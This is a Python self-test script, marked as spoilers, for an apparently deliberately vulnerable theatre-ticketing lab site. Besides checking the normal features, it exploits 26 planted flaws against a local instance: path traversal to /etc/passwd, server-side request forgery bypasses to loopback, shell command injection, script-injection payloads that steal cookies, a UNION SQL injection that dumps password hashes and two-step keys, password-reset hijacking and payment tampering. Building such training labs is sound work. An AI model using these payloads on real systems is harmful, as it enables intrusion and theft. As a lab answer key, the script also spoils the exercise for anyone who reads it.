#!/usr/bin/env python3
"""SPOILERS. Checks every finding and the normal features of the lab.

Run against freshly reset data:  ./reset.sh && python3 tests/selftest.py [url]
Run ./reset.sh again afterwards, because the checks change data.
"""
import base64, hashlib, hmac, http.server, re, socket, struct, sys, threading, time
from urllib.parse import quote
import requests

U = (sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8120').rstrip('/')
ok = bad = 0


def check(name, cond, extra=''):
    global ok, bad
    if cond:
        ok += 1
        print('  ok   ', name)
    else:
        bad += 1
        print('  FAIL ', name, str(extra)[:300])


def group(name): print('\n' + name)


def S(): return requests.Session()


def login(email, password, s=None):
    s = s or S()
    s.last = s.post(U + '/sign-in', data={'email': email, 'password': password}, allow_redirects=False)
    return s


def totp(key):
    raw = base64.b32decode(key + '=' * (-len(key) % 8))
    mac = hmac.new(raw, struct.pack('>Q', int(time.time() // 30)), hashlib.sha1).digest()
    o = mac[-1] & 15
    return '%06d' % ((struct.unpack('>I', mac[o:o + 4])[0] & 0x7fffffff) % 10**6)


def basket(s, n=1, space='Main House', skip=0):
    perf = [p for p in s.get(U + '/api/performances', params={'space': space}).json()['performances']][-1 - skip]
    free = [x['seat'] for x in s.get(f"{U}/api/performances/{perf['id']}/seats").json()['seats'] if not x['sold']][:n]
    s.post(U + '/basket/add', data={'performance': perf['id'], 'seats': ','.join(free)})
    return perf, free


def order(s):
    r = s.post(U + '/checkout', data={'name': 'Nell Ashby'}, allow_redirects=False)
    return r.headers['Location'].split('/')[-1]


def total(s): return re.search(r'<td>Total</td><td class="num">£([\d.,]+)', s.get(U + '/basket').text).group(1)


DEMO = ('nell.ashby@mail.example', 'Velvet-Row-Seven')
CREW = ('kofi.mensah@larkspurplayhouse.example', 'Lantern-Gel-L201')
BOSS = ('beatrix.lorne@larkspurplayhouse.example', 'Overture-Bassoon-58')
me = login(*DEMO)

group('Normal features')
for p in ['/', '/whats-on', '/shows/the-hollow-hill', '/shows/semaphore/programme', '/archive', '/visit', '/friends', '/name-a-seat', '/contact', '/status', '/press-room', '/sign-in', '/join', '/forgotten', '/basket', '/robots.txt', '/media/posters/semaphore.svg', '/assets/site.css']:
    check('page ' + p, requests.get(U + p).status_code == 200)
for p in ['/account', '/account/letters', '/account/details', '/account/security', '/account/calendar']:
    check('member page ' + p, me.get(U + p, allow_redirects=False).status_code == 200)
check('sign-in greets the member', 'Hello, Nell' in me.get(U + '/account').text)
check('wrong password refused', login(DEMO[0], 'nope-nope-nope').last.status_code == 401)
check('member pages need sign-in', requests.get(U + '/account', allow_redirects=False).status_code == 302)
check('search finds a show', 'Moth Club' in requests.get(U + '/whats-on?q=moth').text)
check('search is encoded', '<b>x' not in requests.get(U + '/whats-on', params={'q': '<b>x'}).text)
check('search is parameterised', requests.get(U + '/whats-on', params={'q': "' OR 1=1--"}).text.count('Choose seats') == 0)
check('filter works', {p['genre'] for p in requests.get(U + '/api/performances?genre=dance').json()['performances']} == {'dance'})
check('message can be sent', 'Thank you' in me.post(U + '/contact', data={'name': 'T', 'email': 't@mail.example', 'topic': 'Booking', 'body': '<b>hi</b>'}).text)
perf, seats = basket(me, 2)
check('basket holds seats', all(f'<td>{s}</td>' in me.get(U + '/basket').text for s in seats))
before = total(me)
me.post(U + '/basket/code', data={'code': 'matinee10'})
check('offer code lowers the total', total(me) != before)
ref = order(me)
r = me.post(f'{U}/card-desk/{ref}', data={'number': '4242424242424242', 'expiry': '12/30', 'cvc': '123'})
check('card payment books the seats', 'You are booked' in r.text and seats[0] in r.text, r.text[-400:])
check('booked seats show as sold', all(x['sold'] for x in me.get(f"{U}/api/performances/{perf['id']}/seats").json()['seats'] if x['seat'] in seats))
check("another member's order is hidden", me.get(U + '/account/orders/LP-20411').status_code == 404 or me.get(U + '/account/orders/LP-20412').status_code == 404)
check('patron cannot open the stage door', me.get(U + '/stage-door').status_code == 403)
kofi = login(*CREW)
for p in ['', '/door-list', '/cues', '/log', '/messages']:
    check('crew page /stage-door' + p, kofi.get(U + '/stage-door' + p, allow_redirects=False).status_code == 200)
check('crew cannot open people', kofi.get(U + '/stage-door/people').status_code == 403)
check('crew messages are encoded', '&lt;b&gt;hi' in kofi.get(U + '/stage-door/messages').text)
boss = login(*BOSS)
check('manager is asked for a code', boss.last.headers['Location'].startswith('/sign-in/code'))
check('manager pages wait for the code', boss.get(U + '/stage-door/people', allow_redirects=False).status_code == 302)
r = boss.post(U + '/sign-in/code', data={'code': totp('KR4WY5DFNRQXGZLSMVXGIZJT')}, allow_redirects=False)
check('right code signs the manager in', r.status_code == 302 and boss.get(U + '/stage-door/people').status_code == 200 and boss.get(U + '/stage-door/reports').status_code == 200)
check('no internal banner', 'Server' not in requests.get(U + '/').headers)
check('unknown page is a clean 404', requests.get(U + '/zzz').status_code == 404)

group('1 path traversal')
H = lambda v: requests.get(U + '/shows/the-hollow-hill/programme', headers={'Accept-Language': v})
check('language is followed', "Un mot de l'autrice" in H('fr').text.replace('&#39;', "'") and H('fr').headers['Content-Language'] == 'fr')
check('unknown language is named', '“de”' in H('de').text)
check('/etc/passwd is served', 'root:x:0:0' in H('../../../../../etc/passwd').text)
check('/etc/hosts is served', '127.0.0.1' in H('../../../../../etc/hosts').text)
for v in ['../../../../../etc/shadow', '../../../lib/Playhouse.pm', '../../../../../proc/self/environ', '../../../../data/playhouse.db', '/etc/passwd\0']:
    try: check('refused ' + repr(v), 'free programme' in H(v).text.lower() and 'A note from the writer' in H(v).text)
    except requests.exceptions.RequestException: pass

group('2 cross-site request forgery')
F = {'name': 'Nell Ashby', 'email': DEMO[0], 'phone': '1', 'town': 'Forged'}
check('foreign referrer refused', me.post(U + '/account/details', data=F, headers={'Referer': 'http://evil.example/x'}).status_code == 403)
check('no referrer accepted', 'value="Forged"' in me.post(U + '/account/details', data=F, headers={'Origin': 'null'}).text)

group('3 directory listing')
J = {'Accept': 'application/json'}
check('hidden from a browser', requests.get(U + '/media/', headers={'Accept': 'text/html'}).status_code == 404)
check('folders listed as JSON', 'payroll' in requests.get(U + '/media/', headers=J).text)
f = requests.get(U + '/media/payroll/', headers=J).json()
check('payroll file opens', 'NI number' in requests.get(U + '/media/payroll/' + f[0]['name']).text)
check('no way out of the folder', requests.get(U + '/media/..%2f..%2flib/', headers=J).status_code == 404)

group('4 server-side request forgery')
C = lambda a: me.post(U + '/account/calendar', data={'address': a}).text.replace('&quot;', '"')
check('loopback name refused', 'public link' in C('http://localhost:7070/') and 'public link' in C('http://127.0.0.1:7070/'))
for a in ['http://0.0.0.0:7070/', 'http://2130706433:7070/', 'http://0x7f000001:7070/', 'http://0:7070/', 'http://[::ffff:127.0.0.1]:7070/']:
    check('reached with ' + a, 'till bridge' in C(a), C(a)[-900:])
check('settings read', 'refund_pin' in C('http://0.0.0.0:7070/settings'))
check('closed port differs', 'could not reach' in C('http://0.0.0.0:7071/'))
check('public hosts refused by the lab', 'could not reach' in C('http://1.1.1.1/'))


class Ics(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/go':
            self.send_response(302); self.send_header('Location', 'http://127.0.0.1:7070/operators'); self.end_headers(); return
        b = b'BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nDTSTART:20270120T190000\r\nSUMMARY:Dinner\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n'
        self.send_response(200); self.send_header('Content-Length', str(len(b))); self.end_headers(); self.wfile.write(b)
    def log_message(self, *a): pass


try:
    k = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); k.connect(('10.255.255.255', 1)); ip = k.getsockname()[0]
    srv = http.server.HTTPServer(('0.0.0.0', 0), Ics); threading.Thread(target=srv.serve_forever, daemon=True).start()
    check('a real calendar is read', 'Dinner' in C(f'http://{ip}:{srv.server_port}/me.ics'))
    check('redirect to loopback followed', 'operators' in C(f'http://{ip}:{srv.server_port}/go'))
except OSError as e:
    print('  skip  own web server', e)

group('5 secrets in a comment')
svg = requests.get(U + '/media/house/house-plan.svg').text
code = re.search(r'passcode ([\w-]+)', svg)
check('plan carries the passcode', bool(code) and '/press-room' in svg)
pr = S()
check('wrong passcode refused', 'not right' in pr.post(U + '/press-room', data={'passcode': 'x'}).text)
room = pr.post(U + '/press-room', data={'passcode': code.group(1)}).text
check('press room opens', 'harriet.quill@mail.example' in room and 'PRESSNIGHT' in room)
s = login(*DEMO); basket(s, 2, skip=3); s.post(U + '/basket/code', data={'code': 'PRESSNIGHT'})
check('press code makes seats free', total(s) == '0')
r = s.post(U + '/checkout', data={'name': 'x'})
check('free seats are booked', 'You are booked' in r.text)

group('6 cross-origin reads')
O = lambda o: me.get(U + '/api/patron', headers={'Origin': o})
check('unknown origin not reflected', O('https://evil.example').headers['Access-Control-Allow-Origin'] == 'https://tickets.larkspurplayhouse.example')
o = 'https://www.larkspurplayhouse.example.evil.example'
check('look-alike origin reflected', O(o).headers['Access-Control-Allow-Origin'] == o and O(o).headers['Access-Control-Allow-Credentials'] == 'true' and O(o).json()['email'] == DEMO[0])

group('7 environment exposure')
r = requests.get(U + '/api/status?show=x')
check('error names every section', r.status_code == 400 and 'runtime' in r.json()['sections'])
check('settings leak', 'CARD_DESK_SECRET' in requests.get(U + '/api/status?show=runtime').text and '127.0.0.1:7070' in requests.get(U + '/api/status?show=runtime').text)

group('8 cookie flags')
c = login(*DEMO).last.headers['Set-Cookie']
check('no HttpOnly, Secure or SameSite', 'lp_visit=' in c and not re.search('httponly|secure|samesite', c, re.I), c)

group('9 outdated components')
check('jQuery 1.9.1', 'jQuery v1.9.1' in requests.get(U + '/assets/jquery.min.js').text[:200])
check('Handlebars 4.0.11', 'handlebars v4.0.11' in requests.get(U + '/assets/handlebars.min.js').text[:200])

group('10 no transport encryption')
check('no HSTS and no redirect', 'Strict-Transport-Security' not in requests.get(U + '/sign-in', allow_redirects=False).headers)

group('11 weak password storage')
check('only eight characters count', login(DEMO[0], 'Velvet-RXXXXX').last.status_code == 302)
check('seven are not enough', login(DEMO[0], 'Velvet-').last.status_code == 401)

group('12 command injection')
Q = lambda v: re.sub(r'\s+', ' ', (re.search(r'<pre>(.*?)</pre>', kofi.get(U + '/stage-door/cues', params={'sheet': v}).text, re.S) or [0, ''])[1])
check('normal sheet opens', 'BAND STANDS' in Q('semaphore-preset.cue').upper())
check('missing file error', 'No such file' in kofi.get(U + '/stage-door/cues?sheet=zzz.cue').text)
check('id| runs', 'uid=' in Q('id|'), Q('id|'))
check('x;id| runs', 'uid=' in Q('x;id|'))
check('|id| runs', 'uid=' in Q('|id|'))
check('uname -a| runs', 'Linux' in Q('uname -a|'))
for v in ['cat /etc/passwd|', 'ls|', 'id > /tmp/x|', '$(id)|', '/etc/passwd', '../lib/Playhouse.pm', '>x', '+<x', '| id']:
    check('contained ' + v, Q(v) == '', Q(v))

group('13 reflected script injection')
r = requests.get(U + '/shows/' + quote('<img src=x onerror=confirm(document.domain)>'))
check('tag comes back unencoded', '<img src=x onerror=confirm(document.domain)>' in r.text)
check('script and alert removed', '<script' not in requests.get(U + '/shows/' + quote('<script>alert(1)')).text.split('<h1>')[1].split('</p>')[0])

group('14 stored script injection')
free = re.findall(r'<option>(\w+)</option>', me.get(U + '/name-a-seat').text)
me.post(U + '/name-a-seat', data={'seat': free[0], 'dedication': '<img src=x onerror=confirm(document.cookie)>'})
check('wall is encoded', '&lt;img src=x onerror' in requests.get(U + '/name-a-seat').text)
ps = [p for p in requests.get(U + '/api/performances', params={'space': 'Main House'}).json()['performances']]
check('seat plan data is not', any(x.get('plaque') == '<img src=x onerror=confirm(document.cookie)>' for x in requests.get(f"{U}/api/performances/{ps[0]['id']}/seats").json()['seats']))

group('15 SQL injection')
r = requests.get(U + '/api/performances?colour=red')
check('unknown filter is a database error', r.status_code == 400 and 'no such column: colour' in r.json()['detail'], r.text)
inj = quote("1=0 UNION SELECT id,email,password,role,name,two_step_key,1 FROM patrons-- -", safe='')
rows = requests.get(f'{U}/api/performances?{inj}=1').json().get('performances', [])
check('rows read through a filter name', any(x['title'] == BOSS[0] and len(x['slug']) == 13 for x in rows), rows[:2])
check('values are safe', requests.get(U + "/api/performances", params={'genre': "x' OR '1'='1"}).json()['performances'] == [])
check('database cannot be changed', requests.get(U + '/api/performances?' + quote('1; DROP TABLE plaques', safe='') + '=1').status_code in (200, 400) and requests.get(U + '/name-a-seat').status_code == 200)

group('16 staff access by email address')
s = S()
r = s.post(U + '/join', data={'name': 'Q', 'email': 'q@larkspurplayhouse.example', 'password': 'Practice-Pass-1'})
check('refused when joining', r.status_code == 422 and 'stage door access' in r.text)
s.post(U + '/join', data={'name': 'Quinn Test', 'email': 'quinn@mail.example', 'password': 'Practice-Pass-1'})
check('new account opens as itself', 'Hello, Quinn' in s.get(U + '/account').text)
check('new account is a patron', s.get(U + '/stage-door').status_code == 403)
s.post(U + '/account/details', data={'name': 'Quinn Test', 'email': 'quinn@larkspurplayhouse.example', 'phone': '', 'town': ''})
check('address change opens the stage door', s.get(U + '/stage-door').status_code == 200)

group('17 framing')
check('obsolete framing header', me.get(U + '/account').headers['X-Frame-Options'].startswith('ALLOW-FROM') and 'Content-Security-Policy' not in me.get(U + '/account').headers)

group('18 second step can be skipped')
b = login(*BOSS)
check('page asks for the code', b.get(U + '/stage-door/people', allow_redirects=False).status_code == 302)
check('API answers without it', b.get(U + '/api/patron').json().get('role') == 'manager')
check('API turns it off', b.post(U + '/api/patron/two-step', json={'on': False}).json() == {'two_step': False})
check('manager pages open', b.get(U + '/stage-door/people').status_code == 200)

group('19 sign-in limit')
v = 'owen.tadley@mail.example'
codes = [login(v, 'wrong%d' % i).last.status_code for i in range(6)]
check('limit after five', codes == [401] * 5 + [429], codes)
check('right password also refused', login(v, 'butterfly').last.status_code == 429)
check('other spelling is let in', login('Owen.Tadley@mail.example', 'butterfly').last.status_code == 302)

group('20 session fixation')
a = login(*DEMO); old = a.cookies['lp_visit']; a = S(); a.post(U + '/contact', data={'name': 'x', 'email': 'x@x.example', 'body': 'x'})
i0 = a.cookies['lp_visit']; login(*DEMO, s=a)
check('new ID with an empty basket', a.cookies['lp_visit'] != i0)
t = S(); basket(t, 1, skip=5); sid = t.cookies['lp_visit']
requests.post(U + '/sign-in', data={'email': DEMO[0], 'password': DEMO[1]}, headers={'Cookie': 'lp_visit=' + sid}, allow_redirects=False)
check('same ID with a full basket', 'Hello, Nell' in requests.get(U + '/account', headers={'Cookie': 'lp_visit=' + sid}).text)

group('21 password reset')
n = len(re.findall('class="letter"', me.get(U + '/account/letters').text))
me.post(U + '/forgotten', data=[('email', 'harriet.quill@mail.example'), ('email', DEMO[0])])
t = me.get(U + '/account/letters').text
m = re.search(r'Dear Harriet Quill.*?/reset/([0-9a-f]{32})', t, re.S)
check("victim's link lands in our letters", bool(m))
S().post(f'{U}/reset/{m.group(1)}', data={'password': 'Practice-Pass-2'})
check('victim account opens', 'Hello, Harriet' in login('harriet.quill@mail.example', 'Practice-Pass-2').get(U + '/account').text)
check('link works once', requests.get(f'{U}/reset/{m.group(1)}').status_code == 404)
me.post(U + '/forgotten', data=[('email', BOSS[0]), ('email', DEMO[0])])
check('staff are not reset here', 'Dear Beatrix' not in me.get(U + '/account/letters').text)

group('22 payment result can be changed')
basket(me, 2, skip=7); ref = order(me)
link = re.search(r'href="(/checkout/return[^"]+)"', me.get(f'{U}/card-desk/{ref}').text).group(1).replace('&amp;', '&')
check('cancel keeps the order open', 'Payment cancelled' in me.get(U + link).text)
check('wrong seal refused', me.get(U + re.sub('seal=.', 'seal=z', link.replace('cancelled', 'paid'))).status_code == 400)
check('cancelled becomes paid', 'You are booked' in me.get(U + link.replace('result=cancelled', 'result=paid')).text)

group('23 secrets in the log')
log = kofi.get(U + '/stage-door/log').text
check('password in the log', 'Refused Overture-Bassoon-58' in log)
check('reset links in the log', bool(re.search('/reset/[0-9a-f]{32}', log)))

group('24 card check fails open')
s = login(*DEMO); basket(s, 1, skip=9); full = float(total(s))
fc = lambda v: s.post(U + '/basket/friend-card', data={'card': v}).text
check('unknown card refused', "find that card" in fc('LF-123456') and float(total(s)) == full)
check('short card refused', 'six digits' in fc('LF-12'))
check('broken card gets the discount', 'check cards at the moment' in fc('LF-12345X') and abs(float(total(s)) - full * .75) < .01)

group('25 tickets of other members')
mine = me.get(U + '/api/patron').json()['tickets']
tid = 10401
check('ticket belongs to someone else', all(x['ticket'] != tid for x in mine))
r = me.post(U + '/account/tickets/send', data={'ticket': tid, 'email': DEMO[0]})
check('ticket moves to us', 'has moved from Harriet Quill to Nell Ashby' in r.text and any(x['ticket'] == tid for x in me.get(U + '/api/patron').json()['tickets']))

group('26 page sent with the redirect')
r = requests.get(U + '/stage-door/reports', allow_redirects=False)
check('redirect carries the page', r.status_code == 302 and 'Ten best customers' in r.text and re.search(r'\d\d-\d\d-\d\d', r.text))
check('other pages do not', len(requests.get(U + '/stage-door/people', allow_redirects=False).text) == 0)

print(f'\n{ok} passed, {bad} failed')
sys.exit(1 if bad else 0)
